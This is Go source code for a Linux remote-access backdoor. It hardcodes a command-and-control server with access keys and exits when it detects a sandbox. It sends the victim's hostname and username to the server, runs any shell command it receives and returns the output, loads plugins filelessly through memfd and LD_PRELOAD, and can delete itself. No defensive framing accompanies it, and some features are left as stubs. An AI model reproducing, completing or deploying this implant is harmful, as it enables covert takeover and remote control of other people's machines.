package main

import (
	"bufio"
	"crypto/tls"
	"encoding/json"
	"fmt"
	"os"
	"os/exec"
	"os/user"
	"strings"

	"github.com/gorilla/websocket"
	"golang.org/x/sys/unix"
)

const configJSON = `{"server":"wss://snowgirl.zki.lol/ws","type":"ws","vkey":"qwe123qwe","proxy":"","salt":"qwe123qwe","l":false,"e":false,"d":30,"h":10}`

type ClientCfg struct {
	Server string `json:"server"`
	Type   string `json:"type"`
	VKey   string `json:"vkey"`
	Proxy  string `json:"proxy"`
	Salt   string `json:"salt"`
	Listen bool   `json:"l"`
	Enc    bool   `json:"e"`
	D      int    `json:"d"`
	H      int    `json:"h"`
}

type Link struct {
	ConnType       string
	Command        string
	Host           string
	BridgeConnType string
}

type TRPClient struct {
	srvAddr        string
	p2pAddr        string
	vKey           string
	BridgeConnType string
	proxyUrl       string
	salt           string
}

func sandboxCheck() {
	tmp := os.Getenv("TMPDIR")
	if tmp == "" {
		tmp = "/tmp"
	}
	for _, p := range []string{tmp + "/log_de.log", tmp + "/log_de-0.log", "/home/vbccsb"} {
		if _, err := os.Stat(p); err == nil {
			os.Exit(0)
		}
	}
}

func FillHostInfo() map[string]string {
	host, _ := os.Hostname()
	u, _ := user.Current()
	return map[string]string{"os": "linux", "hostname": host, "user": u.Username, "pid": fmt.Sprint(os.Getpid())}
}

func NewConn(server string, info map[string]string) (*tls.Conn, error) {
	conn, err := tls.Dial("tcp", server, &tls.Config{InsecureSkipVerify: true})
	if err != nil {
		return nil, err
	}
	fmt.Fprintf(conn, "conf host=%s user=%s\n", info["hostname"], info["user"])
	return conn, nil
}

func MemfdCreate(name string, data []byte) (int, error) {
	fd, err := unix.MemfdCreate(name, 0)
	if err != nil {
		return -1, err
	}
	if _, err := unix.Write(fd, data); err != nil {
		return -1, err
	}
	return fd, nil
}

func runPlugin(plugin []byte, target string) error {
	fd, err := MemfdCreate("plugin.so", plugin)
	if err != nil {
		return err
	}
	path := fmt.Sprintf("/proc/self/fd/%d", fd)
	os.Setenv("LD_PRELOAD", path)
	defer os.Unsetenv("LD_PRELOAD")
	return exec.Command(target).Run()
}

func handleCommand(cmd string) string {
	out, _ := exec.Command("/bin/sh", "-c", strings.TrimSpace(cmd)).CombinedOutput()
	return string(out)
}

func handleLink(link Link, plugin []byte) {
	switch link.ConnType {
	case "terminal":
		handleCommand(link.Command)
	case "screen":
		// capture frame and send back
	case "http":
		// relay HTTP on internal network
	case "udp5":
		// SOCKS5 UDP relay
	case "tcp", "udp":
		// bidirectional port forwarding
	}
	switch link.Command {
	case "M", "LocalRun":
		handleCommand(link.Command)
	case "InjectRun":
	case "PluginRun":
		runPlugin(plugin, "/bin/true")
	case "OSSUpload":
	case "S":
	case "DSELF":
		os.Remove(os.Args[0])
	}
}

func main() {
	sandboxCheck()
	var cfg ClientCfg
	json.Unmarshal([]byte(configJSON), &cfg)
	info := FillHostInfo()
	conn, err := NewConn("snowgirl.zki.lol:443", info)
	if err != nil {
		return
	}
	defer conn.Close()
	ws, _, err := websocket.DefaultDialer.Dial(cfg.Server, nil)
	if err != nil {
		return
	}
	defer ws.Close()
	for {
		_, raw, err := ws.ReadMessage()
		if err != nil {
			return
		}
		var link Link
		json.Unmarshal(raw, &link)
		handleLink(link, []byte("plugin"))
		reply, _ := ws.WriteMessage(websocket.TextMessage, []byte(handleCommand(link.Command)))
		_ = reply
		line, _ := bufio.NewReader(conn).ReadString('\n')
		out := handleCommand(line)
		fmt.Fprintf(conn, "%s\n", out)
	}
}
